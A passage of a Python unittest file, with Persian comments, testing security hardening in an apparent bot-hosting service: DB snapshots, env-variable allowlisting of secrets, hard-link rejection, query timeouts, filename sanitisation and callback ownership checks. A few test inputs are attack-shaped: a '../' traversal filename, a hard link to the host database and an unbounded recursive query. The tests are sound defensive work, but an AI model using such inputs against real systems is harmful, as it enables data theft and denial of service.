        c.executescript("CREATE TABLE b (x); CREATE TABLE a (x);"
                        "CREATE TRIGGER tr AFTER DELETE ON a BEGIN INSERT INTO b VALUES (old.x); END;"
                        "INSERT INTO a VALUES (1); INSERT INTO b VALUES (2);")
        c.commit()
        c.close()
        databases._reset_sqlite_file(p)
        c = sqlite3.connect(str(p))
        self.assertEqual(c.execute("SELECT COUNT(*) FROM a").fetchone()[0], 0)
        self.assertEqual(c.execute("SELECT COUNT(*) FROM b").fetchone()[0], 0)
        self.assertEqual(c.execute("SELECT COUNT(*) FROM sqlite_master WHERE type='trigger'").fetchone()[0], 1)
        c.close()

    def test_shadow_detection_does_not_skip_user_tables(self):
        c = sqlite3.connect(":memory:")
        tables = [("docs", "CREATE VIRTUAL TABLE docs USING fts5(body)"), ("docs_users", "CREATE TABLE docs_users (x)")]
        shadow = databases._shadow_tables(_NoTableList(c), tables)
        self.assertNotIn("docs_users", shadow)
        self.assertIn("docs_data", shadow)

    def test_snapshot_falls_back_only_for_non_sqlite(self):
        """L-03: فایل غیر SQLite → کپی ساده؛ دیتابیس قفل → خطا (نه کپی خام)."""
        d = Path(paths.STAGING_DIR) / "s"
        d.mkdir()
        (d / "x.db").write_bytes(b"plain text")
        db_files._snapshot_or_copy(d / "x.db", d / "out" / "x.db")
        self.assertEqual((d / "out" / "x.db").read_bytes(), b"plain text")
        c = sqlite3.connect(str(d / "y.db"))
        c.execute("CREATE TABLE t (x)")
        c.commit()
        c.close()
        with mock.patch.object(db_files, "_sqlite_snapshot", side_effect=sqlite3.OperationalError("database is locked")), \
                mock.patch.object(db_files.time, "sleep", lambda s: None):
            with self.assertRaises(sqlite3.OperationalError):
                db_files._snapshot_or_copy(d / "y.db", d / "out" / "y.db")
        self.assertFalse((d / "out" / "y.db").exists())
        if BACKUP_SUPPORTED:
            db_files._snapshot_or_copy(d / "y.db", d / "out2" / "y.db")
            self.assertTrue(db_files.is_sqlite_header(d / "out2" / "y.db"))

    def test_hard_linked_db_is_ignored(self):
        """H-31: hard link (مثلاً به kodbot.db) هدف عملیات دیتابیس میزبان نمی‌شود."""
        import os
        bot_id, d = self._make_bot(OWNER)
        try:
            os.link(paths.DB_PATH, str(d / "stolen.db"))
        except (OSError, PermissionError, AttributeError):
            self.skipTest("hard link در این محیط ممکن نیست")
        (d / "own.db").write_bytes(b"x")
        self.assertEqual([p.name for p in db_files.find_db_files(d)], ["own.db"])

    def test_untrusted_connection_hardening(self):
        c = sqlite3.connect(":memory:")
        db_files.harden_untrusted_connection(c, 0.001)
        time.sleep(0.01)
        with self.assertRaises(sqlite3.OperationalError):
            c.execute("WITH RECURSIVE r(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM r) SELECT COUNT(*) FROM r").fetchone()
        c.close()


class _NoTableList:
    """اتصالی که PRAGMA table_list را ندارد (SQLite قدیمی) تا مسیر fallback پسوندها آزموده شود."""

    def __init__(self, conn):
        self.conn = conn

    def execute(self, sql, *a):
        if "table_list" in sql:
            raise sqlite3.OperationalError("no such pragma")
        return self.conn.execute(sql, *a)


# ─────────────── L-22 / L-46 / H-13 / H-33 / L-48 : env و نام فایل ───────────────
class EnvAndFileNameTests(_Base):
    def test_double_quoted_unescape_single_pass(self):
        pairs, errors = env_vars.parse_env_text('A="C:\\\\new"\nB="x\\ny"\nC="q\\"z"')
        self.assertEqual(errors, [])
        self.assertEqual(pairs["A"], "C:\\new")
        self.assertEqual(pairs["B"], "x\ny")
        self.assertEqual(pairs["C"], 'q"z')

    def test_control_chars_rejected_and_skipped(self):
        bot_id, _d = self._make_bot(OWNER)
        res = env_vars.set_bot_env_vars(bot_id, {"GOOD": "ok\tv", "BAD": "a\x00b"})
        self.assertEqual(res["added"], ["GOOD"])
        self.assertEqual([k for k, _w in res["rejected"]], ["BAD"])
        with connection.get_db() as conn:
            conn.execute("INSERT INTO bot_env_vars (bot_id, key, value) VALUES (?, 'OLD', ?)", (bot_id, "x\x00"))
        env = env_vars.build_bot_env(bot_id)
        self.assertEqual(env["GOOD"], "ok\tv")
        self.assertNotIn("OLD", env)

    def test_env_allowlist(self):
        """H-13: فقط کلیدهای زیرساختی میزبان؛ اسرار و کلیدهای ناشناخته منتقل نمی‌شوند."""
        bot_id, _d = self._make_bot(OWNER)
        env_vars.set_bot_env_vars(bot_id, {"MY_KEY": "v"})
        with mock.patch.dict(env_vars.os.environ, {"DATABASE_URL": "postgres://u:p@h/db", "PATH": "/usr/bin",
                                                     "LC_ALL": "C.UTF-8"}):
            env = env_vars.build_bot_env(bot_id)
        self.assertNotIn("DATABASE_URL", env)
        self.assertNotIn("BOT_TOKEN", env)
        self.assertEqual(env["PATH"], "/usr/bin")
        self.assertEqual(env["LC_ALL"], "C.UTF-8")
        self.assertEqual(env["MY_KEY"], "v")

    def test_env_quota_and_upsert(self):
        bot_id, _d = self._make_bot(OWNER)
        env_vars.set_bot_env_vars(bot_id, {"A": "1"})
        res = env_vars.set_bot_env_vars(bot_id, {"A": "2"})
        self.assertEqual(res["updated"], ["A"])
        self.assertEqual(env_vars.list_bot_env_vars(bot_id)[0]["value"], "2")
        self.assertTrue(env_vars.delete_bot_env_var(bot_id, "A"))
        self.assertEqual(env_vars.clear_bot_env_vars(bot_id), 0)

    def test_sanitize_keeps_extension(self):
        name = files_util.sanitize_filename("a" * 150 + ".sqlite3")
        self.assertEqual(len(name), 100)
        self.assertTrue(name.endswith(".sqlite3"))
        self.assertEqual(files_util.sanitize_filename("../a b?.py"), "a_b_.py")


# ─────────────── L-35 (routes/hosting.py) : parse امن callback ───────────────
class HostingRouteTests(_Base):
    def _route(self, uid, data):
        return hosting_routes.route_callback(q(uid, data), uid, data, uid, 7, None)

    def test_malformed_ids_raise_value_error(self):
        for data in ("bot_info:abc", "bot_info:", "bot_db_pick:5", "bot_env_show:x:KEY", "bot_env_del:5:"):
            with self.assertRaises(ValueError, msg=data):
                self._route(OWNER, data)

    def test_valid_callback_still_routes_with_ownership(self):
        bot_id, _d = self._make_bot(OWNER, name="Bot_1")
        self._route(OWNER, f"bot_info:{bot_id}")
        self.assertTrue(any("Bot\\_1" in t for t in self.rec.texts(OWNER)))
        self.rec.calls.clear()
        self._route(OTHER, f"bot_info:{bot_id}")
        self.assertFalse(self.rec.texts(OTHER))

    def test_deploy_submit_requires_active_user(self):
        with mock.patch.object(hosting_routes, "is_active_user", lambda uid: False), \
                mock.patch.object(hosting_routes, "handle_deploy_submit") as submit:
            self._route(OTHER, "deploy_submit")
        submit.assert_not_called()


if __name__ == "__main__":
    unittest.main()
